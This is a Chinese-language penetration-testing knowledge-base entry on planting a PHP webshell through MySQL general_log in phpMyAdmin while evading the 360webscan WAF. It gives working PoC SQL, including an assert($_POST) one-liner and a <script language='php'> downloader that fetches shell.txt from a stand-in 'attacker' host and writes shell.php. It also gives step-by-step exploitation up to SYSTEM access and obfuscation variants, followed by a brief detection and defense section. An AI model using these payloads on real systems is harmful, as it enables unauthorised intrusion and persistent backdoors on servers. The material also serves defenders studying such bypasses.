---
id: web-php-rce-general-log-script-language-tag-concat-waf-bypass
title: general_log 写马被 360webscan 拦截后用 <script language="php"> 标签与关键字字符串拼接绕过
type: scenario
domain: web
path: web/php/rce
technique: general-log-script-language-tag-concat-waf-bypass
tags:
- php
- webshell
- waf-bypass
- general-log
- mysql
- 360webscan
- script-tag
- string-concat
- file-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V945
  verified_at: '2026-11-18T02:50:51+08:00'
  notes: 已对照原文与全部21张图核对；PoC SQL、script language=php + 函数名拼接 payload、哥斯拉连接、whoami SYSTEM、mimikatz 抓密码、13389 RDP、360webscan 源码均与原文一致。修正：原文源码截图显示 360webscan(0.1.3.2) 规则实际为 XSS/SQLi 形态（含 <\s*script\b），并非覆盖 <?php/assert/file_get_contents/ 关键字，已按源码改写原理与触发条件，并注明 script 标签通过可能与该接口未被 WAF 覆盖有关，复现需实测。未验证点：WAF 拦截/绕过的因果关系仅为原文作者推断，未独立复现。
url: /docs/web/php/rce/web-php-rce-general-log-script-language-tag-concat-waf-bypass/
draft: false
kb_aliases:
- general_log 写马 WAF 绕过
- script language php 绕过 WAF
- 360webscan 日志写马绕过
- 关键字字符串拼接绕过
- 数据库日志写 shell 被拦截
---

## 一句话结论

通过 phpMyAdmin/PMD 的 SQL 控制台用 general_log 写 webshell 时，若写马 SQL 被 WAF（原文在目标源码中确认存在 360webscan）的内容过滤拦截，可改用 PHP 5 的 `<script language="php">` 脚本标签包裹代码，并把敏感函数名拆成 `"file"."_g"."et_"."contents"` 在运行时拼接，SQL 原文即可原样落盘并被 PHP 解析执行，恢复写马链。

## 原理

- general_log 会把服务端收到的每条 SQL 原文写入 `general_log_file`，因此 `SELECT '...PHP 代码...'` 的字符串字面量会被完整记录到目标文件；文件被 Web 服务器按 PHP 解析时，日志前缀是普通文本，遇到可识别的 PHP 开标签即开始执行。
- 360webscan 是 PHP 层 WAF，在代码里用 `preg_match` 正则检查 GET/POST/Cookie 参数。原文源码截图显示其 get/post/cookie 三组规则主要是 XSS/SQLi 形态：`<script`（含 `<\s*script\b`）、`data:text/html`、alert/confirm/expression/prompt、onload/onclick/onmouseover、`EXEC`、`UNION.+?SELECT`、`and/or` 比较式、注释块、INSERT/UPDATE/DELETE、`load_file(`、`sleep(`、`benchmark(` 等（脚本版本 `WEBSCAN_VERSION` 0.1.3.2）；phpMyAdmin 的 SQL 语句随 POST 请求体提交，写马语句可能被当作请求数据过滤，表现为页面卡住或连接被重置。
- `<script language="php"> ... </script>` 是 PHP 5 解析器支持的脚本标签形式，与 `<?php ... ?>` 语义完全相同；该形式在 PHP 7.0 中被移除。请求文本中不出现 `<?php`/`<?=`，可避开只针对 PHP 开标签的黑名单规则。注意：360webscan 的源码正则本身也含 `<\s*script\b`，本例实测通过更可能是该请求未被 WAF 覆盖（接口未接入过滤或未启用），复现时应先确认过滤是否作用于目标接口。
- 函数名 `file_get_contents` 被拆成 `"file"."_g"."et_"."contents"` 后，请求文本中不存在完整关键字，运行时才由 PHP 拼接成合法函数名并以可变函数 `$b($a)` 调用，绕过基于子串/正则匹配的黑名单。
- 该绕过针对的是"写文件时的 WAF 内容检测"：先落一个下载器（11.php），再让服务器主动下载远程免杀 webshell 内容写入 shell.php，从而连后续 webshell 特征检测也一并避开。

## 触发条件

- 已有 SQL 执行入口（如 phpMyAdmin/PMD 弱口令登录），且账号具备 SUPER/SYSTEM_VARIABLES_ADMIN 权限，可 `SET GLOBAL general_log` 与 `general_log_file`。
- 目标为 PHP 5.x 环境（PHP 7 起不支持 script 标签）。
- 写马请求体确实被 WAF 内容过滤拦截（页面卡住/连接重置），且绕过 payload 实测能到达数据库执行（原文成功截图）；若 WAF 规则对 `<\s*script\b` 生效并覆盖该接口，则本 payload 会被拦，需先实测。
- 已知 Web 根目录绝对路径（phpinfo/报错泄露）。

## 利用步骤

1. 用常规 payload 写马：`SELECT '<?php assert($_POST["cmd"]);?>';`。执行时页面卡住或连接被重置，原文作者据此判断存在 WAF 内容拦截。
2. 先向 Web 目录写纯文本验证 general_log 落盘正常（文本不含 PHP 代码，WAF 不拦）。
3. 改用 script 标签 + 字符串拼接的下载器 payload 写入 11.php（路径替换为目标 Web 根目录）：

```sql
SET global general_log = 'on';
SET global general_log_file = 'C:/Users/Administrator/Desktop/UPUPW_AP5.5_64/htdocs/11.php';
SELECT '<script language="php"> $a="http://attacker:81/shell.txt";$b="file"."_g"."et_"."contents";$b = $b($a);file_put_contents("shell.php",$b); </script>';
```

4. 访问 `http://target/11.php`，服务器执行下载器，把远程 shell.txt 内容写入同目录 `shell.php`。
5. 用哥斯拉等工具连接 `shell.php`；本例落地后 `whoami` 为 `nt authority\system`，Web 进程即 SYSTEM。

## PoC

```sql
-- 被拦截的常规写法（页面卡住/连接重置）
SELECT '<?php assert($_POST["cmd"]);?>';

-- 绕过写法：script 标签 + 函数名拼接 + 可变函数调用
SET global general_log = 'on';
SET global general_log_file = 'C:/Users/Administrator/Desktop/UPUPW_AP5.5_64/htdocs/11.php';
SELECT '<script language="php"> $a="http://attacker:81/shell.txt";$b="file"."_g"."et_"."contents";$b = $b($a);file_put_contents("shell.php",$b); </script>';
```

```text
GET http://target/11.php    # 触发下载，生成 shell.php
```

## 变体与关联

- 变体：敏感函数名可按同样思路拆分，如 `"sys"."tem"`、`"as"."sert"`；也可用 `chr()` 拼接、`base64_decode` 构造函数名。
- 变体：PHP 5 的 `<% %>`（需 asp_tags=On）是同类替代标签；`<?=` 不适用（仍含 `<?`）。
- 变体：也可把 `$_POST` 改写为 `$HTTP_RAW_POST_DATA`/`$_REQUEST` 等正则未覆盖的超全局。
- 关联：[[pentest-initial-access-phpmyadmin-weak-password-general-log-webshell]]——无 WAF 时的基础 general_log 写马链。
- 关联：[[web-php-file-inclusion-upload-jpg-script-tag-lfi]]——同为 `<script language="PHP">` 绕内容检测，但场景是图片上传 + 文件包含。
- 关联：[[web-generic-sqli-360webscan-stacked-outfile-webshell]]、[[web-generic-sqli-360webscan-whitelist-url-bypass]]——同一 WAF 在 SQL 注入场景的其它绕过思路。
- 限制：PHP 7+ 不支持 script 标签；WAF 若先解码归一化再匹配、检测 `"a"."b"` 拼接形态、或按 360webscan 源码实现 `<\s*script\b` 规则并覆盖目标接口，则失效。

## 检测与防御

- 防御：升级到 PHP 7+ 消除 script 标签；WAF 规则补充 `<script language="php">`、`<%`、函数名拼接（如连续 `"."` 引号拼接正则）与 general_log 写文件行为。
- 防御：数据库账号最小权限，禁止业务/Web 管理账号持有 SUPER；`general_log_file` 只允许写非 Web 目录，Web 目录对数据库进程不可写。
- 检测：MySQL 审计中 `SET GLOBAL general_log`/`general_log_file` 变更事件；Web 目录出现带 SQL 时间戳/用户名前缀的 `.php` 文件；短时间内新 `.php` 文件被访问并 POST 命令参数。
- 检测：请求体正则命中 `"?\."\s*\.\s*"` 形态的字符串拼接与 `<script language=` 关键字。
